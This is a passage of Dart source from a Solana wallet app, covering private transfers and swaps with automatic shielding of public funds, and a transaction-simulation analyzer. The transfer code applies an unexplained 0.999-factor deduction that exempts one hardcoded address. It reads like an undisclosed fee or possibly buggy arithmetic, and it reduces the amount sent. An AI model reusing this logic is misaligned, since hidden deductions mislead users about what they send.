    if (_activeWallet == null) throw Exception('No active wallet');
    final walletId = _activeWallet!['id'] as String;
    final privateKeyString =
        await _storageService.getWalletPrivateKey(walletId);
    if (privateKeyString == null) throw Exception('No private key');

    final fullToken = _allTokens.firstWhere(
        (t) => t.mintAddress == token.mintAddress,
        orElse: () => token);

    double needed = 0;

    bool enoughAmount = false;
    final walletAddress = _activeWallet!['publicKey'] as String;

    // Auto-Shield if needed
    if (fullToken.privateBalance < amount) {
      if (fullToken.publicBalance >=
          double.parse((amount - fullToken.privateBalance)
              .toStringAsFixed(token.decimals))) {
        needed = double.parse((amount - fullToken.privateBalance)
            .toStringAsFixed(token.decimals));
        enoughAmount = ((needed * pow(10, token.decimals)).floor() -
                    ((needed * pow(10, token.decimals)).floor() * 0.999)
                        .floor()) >=
                1 &&
            walletAddress != '5STUuhrL8kJ4up9spEY39VJ6ibQCFrg8x8cRV5UeEcfv' &&
            recipient != '5STUuhrL8kJ4up9spEY39VJ6ibQCFrg8x8cRV5UeEcfv';
        logDebug(
            'Auto-Shielding $needed ${token.symbol} for private transaction...');
        await moveTokenBalance(
          token: fullToken,
          amount: needed,
          toPrivate: true,
          recipient: recipient,
        );
        await Future.delayed(const Duration(milliseconds: 1700));
      } else {
        throw Exception(
            'Insufficient private balance and insufficient public balance to cover.');
      }
    }

    String signature;

    if (needed > 0 && enoughAmount) {
      needed += double.parse((needed -
              ((needed * pow(10, fullToken.decimals)).floor() * 0.999).floor() /
                  pow(10, fullToken.decimals))
          .toStringAsFixed(token.decimals));
    }

    final amountToSend =
        double.parse((amount - needed).toStringAsFixed(token.decimals));

    if (amountToSend > 0) {
      signature = await _solanaService.executePrivateTransfer(
        privateKey: privateKeyString,
        recipient: recipient,
        mint: token.mintAddress,
        // amount: needed > 0
        //     ? fullToken.privateBalance +
        //         (enoughAmount
        //             ? double.parse(
        //                 (needed * 0.999).toStringAsFixed(fullToken.decimals))
        //             : needed)
        //     : amount,
        amount: amountToSend.toDouble(),
        decimals: token.decimals,
      );
    } else {
      signature = 'succeeded';
    }

    // Optimistic Update: Manually update local state immediately
    try {
      refreshWalletData(quickLoad: true, force: true);
      // final index =
      //     _allTokens.indexWhere((t) => t.mintAddress == token.mintAddress);
      // if (index != -1) {
      //   final current = _allTokens[index];
      //   _allTokens[index] = Token(
      //     symbol: current.symbol,
      //     name: current.name,
      //     publicBalance: current.publicBalance,
      //     privateBalance: current.privateBalance - amount,
      //     priceUsd: current.priceUsd,
      //     priceChange24h: current.priceChange24h,
      //     mintAddress: current.mintAddress,
      //     decimals: current.decimals,
      //     logoUrl: current.logoUrl,
      //     isCompressed: true, // Now has private balance
      //   );
      //   _filterTokens(); // Update displayed list
      //   notifyListeners();
      // }
    } catch (e) {
      logError('Optimistic update failed: $e');
    }

    // Refresh wallet data after delay
    // refreshWalletData();
    // await Future.delayed(const Duration(seconds: 2));

    return signature;
  }

  Future<void> executePrivateSwap({
    required Token fromToken,
    required Token toToken,
    required double amount,
    required double? expectedOutputAmount,
    int slippageBps = 500,
  }) async {
    if (_activeWallet == null) throw Exception('No active wallet');
    final walletId = _activeWallet!['id'] as String;
    final privateKeyString =
        await _storageService.getWalletPrivateKey(walletId);
    if (privateKeyString == null) throw Exception('No private key');

    // Auto-Shield/Reveal logic
    // Usually Private Swap implies Private Input -> Private Output (or Public Output if unshielded later)
    // The current implementation uses privateKey and presumably calls executePrivateSwap which likely expects Private funds.
    // If the user is in Private Mode, they want to use Private funds.

    final fullFromToken = _allTokens.firstWhere(
        (t) => t.mintAddress == fromToken.mintAddress,
        orElse: () => fromToken);

    double needed = 0;

    bool enoughAmount = false;
    final walletAddress = _activeWallet!['publicKey'] as String;

    // If implementing "Nullify as needed" for swap
    if (fullFromToken.privateBalance < amount) {
      needed = double.parse((amount - fullFromToken.privateBalance)
          .toStringAsFixed(fromToken.decimals));
      enoughAmount = ((needed * pow(10, fromToken.decimals)).floor() -
                  ((needed * pow(10, fromToken.decimals)).floor() * 0.999)
                      .floor()) >=
              1 &&
          walletAddress != '5STUuhrL8kJ4up9spEY39VJ6ibQCFrg8x8cRV5UeEcfv';
      if (fullFromToken.publicBalance >= needed) {
        logDebug('Auto-Shielding $needed ${fromToken.symbol} for swap...');
        await moveTokenBalance(
            token: fullFromToken, amount: needed, toPrivate: true);
        await Future.delayed(const Duration(milliseconds: 1700));
      } else {
        throw Exception('Insufficient funds for private swap');
      }
    }

    logDebug("private swapping");

    if (needed > 0 && enoughAmount) {
      needed = double.parse((needed -
              ((needed * pow(10, fromToken.decimals)).floor() * 0.999).floor() /
                  pow(10, fromToken.decimals))
          .toStringAsFixed(fromToken.decimals));
    } else {
      needed = 0;
    }

    final amountToSend =
        double.parse((amount - needed).toStringAsFixed(fromToken.decimals));

    final outputAmount = await _solanaService.executePrivateSwap(
      privateKey: privateKeyString,
      fromMint: fromToken.mintAddress,
      toMint: toToken.mintAddress,
      amount: amountToSend,
      fromDecimals: fromToken.decimals,
      toDecimals: toToken.decimals,
      fromSymbol: fromToken.symbol,
      toSymbol: toToken.symbol,
      expectedOutputAmount: expectedOutputAmount,
      slippageBps: slippageBps,
    );

    logDebug("private swapped");
    logDebug('$outputAmount');

    try {
      refreshWalletData(quickLoad: true, force: true);
      // final index =
      //     _allTokens.indexWhere((t) => t.mintAddress == fromToken.mintAddress);
      // if (index != -1) {
      //   final current = _allTokens[index];
      //   // Simple local math to show immediate effect
      //   _allTokens[index] = Token(
      //     symbol: current.symbol,
      //     name: current.name,
      //     publicBalance: current.publicBalance - needed,
      //     privateBalance: current.privateBalance - (amount - needed),
      //     priceUsd: current.priceUsd,
      //     priceChange24h: current.priceChange24h,
      //     mintAddress: current.mintAddress,
      //     decimals: current.decimals,
      //     logoUrl: current.logoUrl,
      //     isCompressed: (current.privateBalance - amount) >
      //         0, // Check if still has private
      //   );
      // }

      // final buyIndex =
      //     _allTokens.indexWhere((t) => t.mintAddress == toToken.mintAddress);
      // if (buyIndex != -1) {
      //   final current = _allTokens[buyIndex];
      //   // Simple local math to show immediate effect
      //   _allTokens[buyIndex] = Token(
      //     symbol: current.symbol,
      //     name: current.name,
      //     publicBalance: current.publicBalance,
      //     privateBalance: current.privateBalance + outputAmount,
      //     priceUsd: current.priceUsd,
      //     priceChange24h: current.priceChange24h,
      //     mintAddress: current.mintAddress,
      //     decimals: current.decimals,
      //     logoUrl: current.logoUrl,
      //     isCompressed: (current.privateBalance - amount) >
      //         0, // Check if still has private
      //   );
      // } else {
      //   _allTokens.add(
      //     Token(
      //       symbol: toToken.symbol,
      //       name: toToken.name,
      //       publicBalance: toToken.publicBalance,
      //       privateBalance: toToken.privateBalance + outputAmount,
      //       priceUsd: toToken.priceUsd,
      //       priceChange24h: toToken.priceChange24h,
      //       mintAddress: toToken.mintAddress,
      //       decimals: toToken.decimals,
      //       logoUrl: toToken.logoUrl,
      //       isCompressed: toToken.isCompressed,
      //       isNft: toToken.isNft,
      //     ),
      //   );
      // }
      // _filterTokens(); // Update displayed list

      // Analytics: Log Swap (Private)
      _analytics.logEvent(
        eventType: 'swap',
        tokenSymbol: fromToken.symbol,
        tokenMint: fromToken.mintAddress,
        amount: amount,
        amountUsd: amount * fromToken.priceUsd,
        network: _networkType,
        isPrivate: true,
        metadata: jsonEncode({
          'swapType': 'private', // Explicitly private
          'from': fromToken.symbol,
          'to': toToken.symbol,
          'outputAmount': outputAmount,
        }),
      );

      // notifyListeners();
    } catch (e) {
      logError('Optimistic update failed: $e');
    }

    // Refresh balances
    // refreshWalletData();
  }

  // Analyze Transaction (Simulation & Metadata)
  // Used by Browser and WalletConnect
  Future<Map<String, dynamic>> analyzeTransaction(String txBase64) async {
    try {
      final txBytes = base64Decode(txBase64);
      final tx = SignedTx.decode(txBase64);
      final message = tx.compiledMessage;
      final keys = message.accountKeys.map((k) => k.toString()).toList();

      final preAccounts = await getMultipleAccounts(keys);
      final simResult =
          await simulateTransaction(txBytes, inspectAddresses: keys);

      String details = "Transaction Request";
      List<SimulationChange> changes = [];
      String? error;

      if (simResult['success'] == true && simResult['accounts'] != null) {
        final postAccountList = simResult['accounts'] as List;
        final myAddress = activeAddress;

        // Helper to extract amount
        double getAmount(Map<String, dynamic>? accountData) {
          if (accountData == null) return 0;
          if (accountData['data'] is Map &&
              accountData['data']['program'] == 'spl-token') {
            final info = accountData['data']['parsed']['info'];
            if (info['tokenAmount'] == null) return 0;
            return double.tryParse(
                    info['tokenAmount']['uiAmountString'] ?? "0") ??
                0;
          }
          return (accountData['lamports'] ?? 0) / 1000000000.0;
        }

        // Known Mints constants
        final knownMints = {
          'So11111111111111111111111111111111111111112': 'SOL',
          'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v': 'USDC',
          'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB': 'USDT',
          '4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R': 'RAY',
          'JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN': 'JUP',
          'DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263': 'BONK',
          'm3eppQ7sMvM5tFwJ3S1E8M4Q9aF7x2K5Yy7e8X3a1L': 'MEEP',
        };

        for (int i = 0; i < keys.length; i++) {
          if (i >= postAccountList.length) continue;

          final address = keys[i];
          final preData = (i < preAccounts.length) ? preAccounts[i] : null;
          final postData = postAccountList[i];

          final preBal = getAmount(preData);
          final postBal = getAmount(postData);
          final diff = postBal - preBal;

          String symbol = "SOL";
          String? displayAddress;

          Map<String, dynamic>? splData = postData;
          if (splData == null ||
              !(splData['data'] is Map &&
                  splData['data']['program'] == 'spl-token')) {
            splData = preData;
          }

          if (splData != null &&
              splData['data'] is Map &&
              splData['data']['program'] == 'spl-token') {
            final info = splData['data']['parsed']['info'];
            final mint = info['mint'] as String?;
            final owner = info['owner'] as String?;

            if (owner != null) displayAddress = owner;

            if (mint != null) {
              if (knownMints.containsKey(mint)) {
                symbol = knownMints[mint]!;
              } else {
                try {
                  final metadata = await getTokenMetadata(mint);
                  if (metadata.containsKey('symbol')) {
                    symbol = metadata['symbol']!;
                  } else {
                    symbol = "SPL (${mint.substring(0, 4)}..)";
                  }
                } catch (_) {
                  symbol = "SPL (${mint.substring(0, 4)}..)";
                }
              }
            } else {
              symbol = "SPL";
            }
          }

          if (diff.abs() > 0.000000001) {
            String formatted = (diff >= 0 ? "+" : "") + diff.toStringAsFixed(9);
            if (formatted.contains('.')) {
              formatted = formatted
                  .replaceAll(RegExp(r"0*$"), "")
                  .replaceAll(RegExp(r"\.$"), "");
            }

            changes.add(SimulationChange(displayAddress ?? address, diff,
                formatted, (displayAddress ?? address) == myAddress,
                symbol: symbol == "SOL" ? null : symbol));
          }
        }

        changes.sort((a, b) {
          if (a.isMe) return -1;
          if (b.isMe) return 1;
          return 0;
        });

        if (changes.isEmpty) {
          details = "No SOL balance changes detected.";
        }
      } else {
        error =
            "Simulation Failed: ${simResult['error']}\nLogs:\n${simResult['logs']}";
        details = error;
      }

      return {
        'success': error == null,
        'changes': changes,
        'details': details,
        'error': error,
      };
    } catch (e) {
      debugPrint("Analysis error: $e");
      return {
        'success': false,
        'changes': <SimulationChange>[],
        'details': "Error analyzing transaction: $e",
        'error': e.toString(),
      };
    }
  }
}
